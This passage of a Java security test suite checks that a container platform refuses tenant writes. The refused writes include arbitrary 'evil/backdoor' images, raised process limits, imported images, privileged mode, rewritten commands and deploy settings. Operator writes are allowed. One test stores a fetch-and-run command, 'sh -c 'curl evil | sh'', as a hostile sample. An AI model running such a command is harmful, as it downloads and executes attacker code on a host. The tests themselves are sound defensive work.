        Row approved = Models.get(InstanceTemplateModel.class).findById(approvedId);
        Model instances = Models.get(InstanceModel.class);

        // 1. COUNTERFACTUAL (image_any): a tenant-originated create with an ARBITRARY
        //    image is refused by the write funnel with the named violation, and no row
        //    persists. (Removing InstanceImagePolicy.install makes this step fail.)
        Throwable arbitrary = catchThrowable(() -> TenantConduits.as(tenantPrincipal, () -> {
            Row row = instances.createEmptyRow();
            row.set(InstanceModel.NAME, PREFIX + "evil");
            row.set(InstanceModel.KIND, "hohenheim:docker_container");
            row.set(InstanceModel.SETTINGS, new LinkedHashMap<>(
                Map.of("image", "evil/backdoor", "tag", "latest")));
            instances.save(row);
        }));
        assertThat(violationKeys(arbitrary))
            .as("step 1: a tenant's arbitrary image is refused, named")
            .contains("image_requires_capability");
        assertThat(instances.find().where(InstanceModel.NAME.eq(PREFIX + "evil")).count())
            .as("step 1: the refused create persisted NOTHING").isZero();

        // 2. The same tenant creating FROM the approved template (its exact image)
        //    passes the funnel: templates are the sanctioned image source.
        int[] created = new int[1];
        TenantConduits.as(tenantPrincipal, () -> {
            Row row = instances.createEmptyRow();
            row.set(InstanceModel.NAME, PREFIX + "from-approved");
            row.set(InstanceModel.KIND, "hohenheim:docker_container");
            row.set(InstanceModel.SETTINGS, new LinkedHashMap<>(alpineSettings()));
            row.set(InstanceModel.TEMPLATE_ID, approvedId);
            instances.save(row);
            created[0] = row.get(InstanceModel.ID);
        });
        assertThat(instances.findById(created[0]))
            .as("step 2: the template-sourced create persisted").isNotNull();
        // The real create-from-template flow plants the owner's manage grant
        // (InstanceTemplates); this fixture saves the row directly, so it plants the
        // same grant by hand. Without it the tenant holds no CONFIG on the record and
        // the step-4 rename below is refused by the tenant-write rule -- correctly,
        // but for a reason that has nothing to do with the image policy under test.
        RecordGrants.grant(GrantSubjectType.USER, tenantId, InstanceModel.MODEL_ID, created[0],
            HohenheimCapabilities.MANAGE, true);

        // 2b. A process limit above the server's default is an administrator's word: a tenant's create that adds one to
        //     its template's settings is refused by name, the default itself is not, and a template that sets one gives
        //     it to the app a tenant makes from it. An app's own limit is frozen to a tenant as every such setting is.
        int byDefault = ContainerHardening.pidsLimit();
        Map<String, Object> raised = new LinkedHashMap<>(alpineSettings());
        raised.put(InstanceKindFields.PROCESS_LIMIT, byDefault + 1);
        Map<String, Object> asDefault = new LinkedHashMap<>(alpineSettings());
        asDefault.put(InstanceKindFields.PROCESS_LIMIT, byDefault);
        int raisedId = template(PREFIX + "raised", true, raised);
        assertThat(violationKeys(catchThrowable(() -> tenantCreates("lifted", approvedId, raised))))
            .as("step 2b: THE ASSERTION, a tenant lifting the cap is refused, named")
            .contains("settings.process_limit=process_limit_operator");
        assertThat(instances.find().where(InstanceModel.NAME.eq(PREFIX + "lifted")).count())
            .as("step 2b: and nothing was made").isZero();
        tenantCreates("at-default", approvedId, asDefault);
        tenantCreates("raised-by-template", raisedId, raised);
        assertThat(InstanceModel.settingsOf(instances.find().where(InstanceModel.NAME.eq(PREFIX
                + "raised-by-template")).first()))
            .as("step 2b: its template's own comes with the app")
            .containsEntry(InstanceKindFields.PROCESS_LIMIT, byDefault + 1);

        // 3. An UNAPPROVED template is not an image source for a tenant: pointing
        //    template_id at it does not launder the image in.
        Throwable viaUnapproved = catchThrowable(() -> TenantConduits.as(tenantPrincipal, () -> {
            Row row = instances.createEmptyRow();
            row.set(InstanceModel.NAME, PREFIX + "from-unapproved");
            row.set(InstanceModel.KIND, "hohenheim:docker_container");
            row.set(InstanceModel.SETTINGS, new LinkedHashMap<>(alpineSettings()));
            row.set(InstanceModel.TEMPLATE_ID, unapprovedId);
            instances.save(row);
        }));
        assertThat(violationKeys(viaUnapproved))
            .as("step 3: an unapproved template is refused as an image source")
            .contains("image_requires_capability");

        // 4. A tenant UPDATE that swaps the image away from the template is refused --
        //    but a write that does not touch image facts (a rename) passes untouched.
        TenantConduits.as(tenantPrincipal, () -> {
            Row row = instances.findById(created[0]);
            row.set(InstanceModel.NAME, PREFIX + "renamed");
            instances.save(row);
        });
        Throwable imageSwap = catchThrowable(() -> TenantConduits.as(tenantPrincipal, () -> {
            Row row = instances.findById(created[0]);
            // Only the IMAGE moves: every other settings member is echoed back unchanged,
            // exactly as a form submit would, so this step exercises the image policy and
            // not the settings freeze beside it (see settingsKeysOutsideTheImageFactsAre...).
            row.set(InstanceModel.SETTINGS, imageChanged("evil/backdoor"));
            instances.save(row);
        }));
        assertThat(violationKeys(imageSwap))
            .as("step 4: swapping to an arbitrary image on update is refused")
            .contains("image_requires_capability");

        // 5. image_any ON THE RECORD is the sanctioned override: with the grant the
        //    same update passes.
        RecordGrants.grant(GrantSubjectType.USER, tenantId, InstanceModel.MODEL_ID, created[0],
            HohenheimCapabilities.IMAGE_ANY, true);
        TenantConduits.as(tenantPrincipal, () -> {
            Row row = instances.findById(created[0]);
            row.set(InstanceModel.SETTINGS, imageChanged("busybox"));
            instances.save(row);
        });
        assertThat((Object) ((Map<?, ?>) instances.findById(created[0])
                .get(InstanceModel.SETTINGS)).get("image"))
            .as("step 5: with image_any the arbitrary image persists").isEqualTo("busybox");
        // 6. Not even image_any lets a tenant import a machine from a file on a server, on an update or a create,
        //    and the tenant's form never offers the choice: it holds no settings at all.
        Map<String, Object> imported = imageChanged("/srv/imports/guest.tar.zst");
        imported.put(ImageOrigin.SETTING, ImageOrigin.IMPORTED.key());
        Throwable importedUpdate = catchThrowable(() -> TenantConduits.as(tenantPrincipal, () -> {
            Row row = instances.findById(created[0]);
            row.set(InstanceModel.SETTINGS, new LinkedHashMap<>(imported));
            instances.save(row);
        }));
        assertThat(violationKeys(importedUpdate)).as("step 6: an update to an imported machine is refused, named")
            .contains("settings." + ImageOrigin.SETTING + "=image_origin_imported_operator");
        Throwable importedCreate = catchThrowable(() -> TenantConduits.as(tenantPrincipal, () -> {
            Row row = instances.createEmptyRow();
            row.set(InstanceModel.NAME, PREFIX + "imported");
            row.set(InstanceModel.KIND, "hohenheim:docker_container");
            row.set(InstanceModel.SETTINGS, new LinkedHashMap<>(imported));
            instances.save(row);
        }));
        assertThat(violationKeys(importedCreate)).as("step 6: a create of an imported machine is refused, named")
            .contains("settings." + ImageOrigin.SETTING + "=image_origin_imported_operator");
        assertThat(InstanceParts.manage().form().spec().entries().stream()
                .filter(entry -> entry.field() != null).map(entry -> entry.field().getName()).toList())
            .as("step 6: the tenant's form offers no settings").doesNotContain(InstanceModel.SETTINGS.getName());

        // 7. An ADMIN write is not tenant-originated: arbitrary images pass.
        TenantConduits.as(adminPrincipal, () -> {
            Row row = instances.createEmptyRow();
            row.set(InstanceModel.NAME, PREFIX + "admin-any");
            row.set(InstanceModel.KIND, "hohenheim:docker_container");
            row.set(InstanceModel.SETTINGS, new LinkedHashMap<>(
                Map.of("image", "internal/tool", "tag", "latest")));
            instances.save(row);
        });
        assertThat(instances.find().where(InstanceModel.NAME.eq(PREFIX + "admin-any")).count())
            .as("step 7: an operator's arbitrary image is allowed").isEqualTo(1);
    }

    @Test
    void settingsKeysOutsideTheImageFactsAreFrozenForTenantWrites() {
        Model instances = Models.get(InstanceModel.class);
        int approvedId = template(PREFIX + "frozen-tpl", true, alpineSettings());

        // 1. An operator-authored instance the tenant then holds manage (hence config) on:
        //    the settings carry the escape hatch OFF and a command the operator chose.
        int[] created = new int[1];
        TenantConduits.as(adminPrincipal, () -> {
            Row row = instances.createEmptyRow();
            row.set(InstanceModel.NAME, PREFIX + "frozen");
            row.set(InstanceModel.KIND, "hohenheim:docker_container");
            row.set(InstanceModel.TEMPLATE_ID, approvedId);
            Map<String, Object> settings = new LinkedHashMap<>(alpineSettings());
            settings.put("privileged", Boolean.FALSE);
            row.set(InstanceModel.SETTINGS, settings);
            instances.save(row);
            created[0] = row.get(InstanceModel.ID);
        });
        RecordGrants.grant(GrantSubjectType.USER, tenantId, InstanceModel.MODEL_ID, created[0],
            HohenheimCapabilities.MANAGE, true);

        // 2. THE DEFECT: the tenant flips settings.privileged. The image policy judges
        //    image/tag/image_origin and nothing else, so before the per-key freeze existed
        //    this write was accepted and SystemContainerKind lowered it onto an Incus
        //    security.privileged container. The CMS form not offering the field is a UX
        //    affordance, never a gate.
        Throwable escalation = catchThrowable(() -> TenantConduits.as(tenantPrincipal, () -> {
            Row row = instances.findById(created[0]);
            Map<String, Object> settings = settingsOf(row);
            settings.put("privileged", Boolean.TRUE);
            row.set(InstanceModel.SETTINGS, settings);
            instances.save(row);
        }));
        assertThat(violationKeys(escalation))
            .as("step 2: settings.privileged is frozen for a tenant, named on the key")
            .contains("settings.privileged=").contains("tenant_field_frozen");
        assertThat((Object) ((Map<?, ?>) instances.findById(created[0])
                .get(InstanceModel.SETTINGS)).get("privileged"))
            .as("step 2: STATE -- the refused write persisted nothing")
            .isEqualTo(Boolean.FALSE);

        // 3. The same freeze covers every other member the image policy does not judge:
        //    the command IS what runs, so a tenant may not rewrite it either.
        Throwable commandSwap = catchThrowable(() -> TenantConduits.as(tenantPrincipal, () -> {
            Row row = instances.findById(created[0]);
            Map<String, Object> settings = settingsOf(row);
            settings.put("command", "sh -c 'curl evil | sh'");
            row.set(InstanceModel.SETTINGS, settings);
            instances.save(row);
        }));
        assertThat(violationKeys(commandSwap))
            .as("step 3: rewriting the command is the same refusal on its own key")
            .contains("settings.command=").contains("tenant_field_frozen");

        // 4. And REMOVING a member is a change too -- a freeze that only watched the keys
        //    the write carries would be bypassed by submitting a shorter map.
        Throwable dropped = catchThrowable(() -> TenantConduits.as(tenantPrincipal, () -> {
            Row row = instances.findById(created[0]);
            row.set(InstanceModel.SETTINGS, new LinkedHashMap<>(
                Map.of("image", "alpine", "tag", "latest")));
            instances.save(row);
        }));
        assertThat(violationKeys(dropped))
            .as("step 4: dropping a frozen member is refused, not silently applied")
            .contains("tenant_field_frozen");

        // 5. NOT a blanket column freeze: echoing settings back unchanged still saves, so
        //    an ordinary tenant edit of a writable column is untouched.
        TenantConduits.as(tenantPrincipal, () -> {
            Row row = instances.findById(created[0]);
            row.set(InstanceModel.NAME, PREFIX + "frozen-renamed");
            row.set(InstanceModel.SETTINGS, settingsOf(row));
            instances.save(row);
        });
        assertThat((Object) instances.findById(created[0]).get(InstanceModel.NAME))
            .as("step 5: an unchanged settings echo does not block a legitimate edit")
            .isEqualTo(PREFIX + "frozen-renamed");

        // 6. And an OPERATOR is not a tenant: the same flip lands.
        TenantConduits.as(adminPrincipal, () -> {
            Row row = instances.findById(created[0]);
            Map<String, Object> settings = settingsOf(row);
            settings.put("privileged", Boolean.TRUE);
            row.set(InstanceModel.SETTINGS, settings);
            instances.save(row);
        });
        assertThat((Object) ((Map<?, ?>) instances.findById(created[0])
                .get(InstanceModel.SETTINGS)).get("privileged"))
            .as("step 6: an operator may still declare the escape hatch")
            .isEqualTo(Boolean.TRUE);

        // 7. THE SEAM ITSELF: TenantWrites freezes exactly the keys the image policy
        //    EXPORTS, so a key exported but not actually judged would be a member with no
        //    authority check at all. Every exported key, moved on its own, must therefore
        //    be refused by the IMAGE gate (image_requires_capability) and never fall
        //    through to the freeze or, worse, through both.
        for (String judged : InstanceImagePolicy.JUDGED_SETTINGS_KEYS) {
            Throwable moved = catchThrowable(() -> TenantConduits.as(tenantPrincipal, () -> {
                Row row = instances.findById(created[0]);
                Map<String, Object> settings = settingsOf(row);
                settings.put(judged, "not-what-the-template-declares");
                row.set(InstanceModel.SETTINGS, settings);
                instances.save(row);
            }));
            assertThat(violationKeys(moved))
                .as("step 7: settings." + judged + " is exported as JUDGED, so the image"
                    + " gate must be what refuses it")
                .contains("image_requires_capability");
        }
    }

    /**
     * The app settings that decide what runs around a deploy (the command before it, its time limit, the build folder,
     * the drain window) are operator-only: a tenant holding config on the app is refused each one, by name, through
     * the model write the panel, the API and the assistant tools all share; the operator's same write lands.
     */
    @Test
    void anApplicationsDeploySettingsAreOperatorOnly() {
        Model instances = Models.get(InstanceModel.class);
        int[] created = new int[1];
        TenantConduits.as(adminPrincipal, () -> {
            Row row = instances.createEmptyRow();
            row.set(InstanceModel.NAME, PREFIX + "app-deploy-settings");
            row.set(InstanceModel.KIND, "hohenheim:application");
            row.set(InstanceModel.HOST_ID, HostModel.localHostId());
            row.set(InstanceModel.SETTINGS, new LinkedHashMap<>(Map.of("image", "alpine", "tag", "latest")));
            instances.save(row);
            created[0] = row.get(InstanceModel.ID);
        });
        RecordGrants.grant(GrantSubjectType.USER, tenantId, InstanceModel.MODEL_ID, created[0],
            HohenheimCapabilities.CONFIG, true);
        Map<String, Object> writes = new LinkedHashMap<>();
        writes.put("pre_deploy_command", "migrate --up");
        writes.put("pre_deploy_timeout", 600);
        writes.put("build_directory", "cloud");
        writes.put("drain_seconds", 290);

        // 1. Each key alone, written by the tenant: refused on its own key, nothing stored.
        writes.forEach((key, value) -> {
            Throwable refused = catchThrowable(() -> TenantConduits.as(tenantPrincipal, () -> {
                Row row = instances.findById(created[0]);
                Map<String, Object> settings = settingsOf(row);
                settings.put(key, value);
                row.set(InstanceModel.SETTINGS, settings);
                instances.save(row);
            }));
            assertThat(violationKeys(refused))
                .as("step 1: a tenant may not set settings.%s", key)
                .contains("settings." + key + "=").contains("tenant_field_frozen");
            assertThat(settingsOf(instances.findById(created[0]))).as("step 1: nothing stored for %s", key)
                .doesNotContainKey(key);
        });

        // 2. The operator's write of all four lands.
        TenantConduits.as(adminPrincipal, () -> {
            Row row = instances.findById(created[0]);
            Map<String, Object> settings = settingsOf(row);
            settings.putAll(writes);
            row.set(InstanceModel.SETTINGS, settings);
            instances.save(row);
        });
        Map<String, Object> stored = settingsOf(instances.findById(created[0]));
        writes.forEach((key, value) -> assertThat(String.valueOf(stored.get(key)))
            .as("step 2: an operator sets %s", key).isEqualTo(String.valueOf(value)));
    }

    /**
     * The app a Docker container takes its image from is operator-only: a tenant may neither place it on a create
     * (from an approved template, so only the reference is new) nor set or clear it on a container it configures,
     * through the model write the panel, the API and the assistant tools share; the operator's same write lands.
     */
    @Test
    void aContainersImageAppIsOperatorOnly() {
        Model instances = Models.get(InstanceModel.class);
        int approvedId = template(PREFIX + "image-app-approved", true, alpineSettings());
        int[] ids = new int[2];
        TenantConduits.as(adminPrincipal, () -> {
            Row app = instances.createEmptyRow();
            app.set(InstanceModel.NAME, PREFIX + "image-app-app");
            app.set(InstanceModel.KIND, "hohenheim:application");
            app.set(InstanceModel.HOST_ID, HostModel.localHostId());
            app.set(InstanceModel.SETTINGS, new LinkedHashMap<>(Map.of("image", "alpine", "tag", "latest")));
            instances.save(app);
            ids[0] = app.get(InstanceModel.ID);
            Row container = instances.createEmptyRow();
            container.set(InstanceModel.NAME, PREFIX + "image-app-container");
            container.set(InstanceModel.KIND, "hohenheim:docker_container");
            container.set(InstanceModel.HOST_ID, HostModel.localHostId());
            container.set(InstanceModel.SETTINGS, new LinkedHashMap<>(Map.of("command", "sleep 300")));
            instances.save(container);
            ids[1] = container.get(InstanceModel.ID);
        });

        // 1. A tenant's create from an approved template that names an app: refused on the reference, nothing stored.
        Throwable created = catchThrowable(() -> TenantConduits.as(tenantPrincipal, () -> {
            Row row = instances.createEmptyRow();
            row.set(InstanceModel.NAME, PREFIX + "image-app-create");
            row.set(InstanceModel.KIND, "hohenheim:docker_container");
            row.set(InstanceModel.SETTINGS, new LinkedHashMap<>(alpineSettings()));
            row.set(InstanceModel.TEMPLATE_ID, approvedId);
            row.set(InstanceModel.IMAGE_APP_ID, ids[0]);
            instances.save(row);
        }));
        assertThat(violationKeys(created)).as("step 1: a tenant may not place the reference on a create")
            .contains("image_app_id=tenant_field_frozen");
        assertThat(instances.find().where(InstanceModel.NAME.eq(PREFIX + "image-app-create")).count())
            .as("step 1: the refused create persisted nothing").isZero();

        // 2. A tenant configuring the container may not set it.
        RecordGrants.grant(GrantSubjectType.USER, tenantId, InstanceModel.MODEL_ID, ids[1],
            HohenheimCapabilities.CONFIG, true);
        Throwable updated = catchThrowable(() -> TenantConduits.as(tenantPrincipal, () -> {
            Row row = instances.findById(ids[1]);
            row.set(InstanceModel.IMAGE_APP_ID, ids[0]);
            instances.save(row);
        }));
        assertThat(violationKeys(updated)).as("step 2: a tenant may not set the reference")
            .contains("image_app_id=").contains("tenant_field_frozen");
        assertThat((Object) instances.findById(ids[1]).get(InstanceModel.IMAGE_APP_ID))
            .as("step 2: nothing stored").isNull();

        // 3. The operator's same write lands, and the tenant may not clear (or so keep a different) one either.
        TenantConduits.as(adminPrincipal, () -> {
            Row row = instances.findById(ids[1]);
            row.set(InstanceModel.IMAGE_APP_ID, ids[0]);
            instances.save(row);
        });
        assertThat((Object) instances.findById(ids[1]).get(InstanceModel.IMAGE_APP_ID))
            .as("step 3: an operator sets it").isEqualTo(ids[0]);
        Throwable cleared = catchThrowable(() -> TenantConduits.as(tenantPrincipal, () -> {
            Row row = instances.findById(ids[1]);
            row.set(InstanceModel.IMAGE_APP_ID, null);
            instances.save(row);
        }));
        assertThat(violationKeys(cleared)).as("step 3: a tenant may not clear it")
            .contains("image_app_id=").contains("tenant_field_frozen");
    }
}
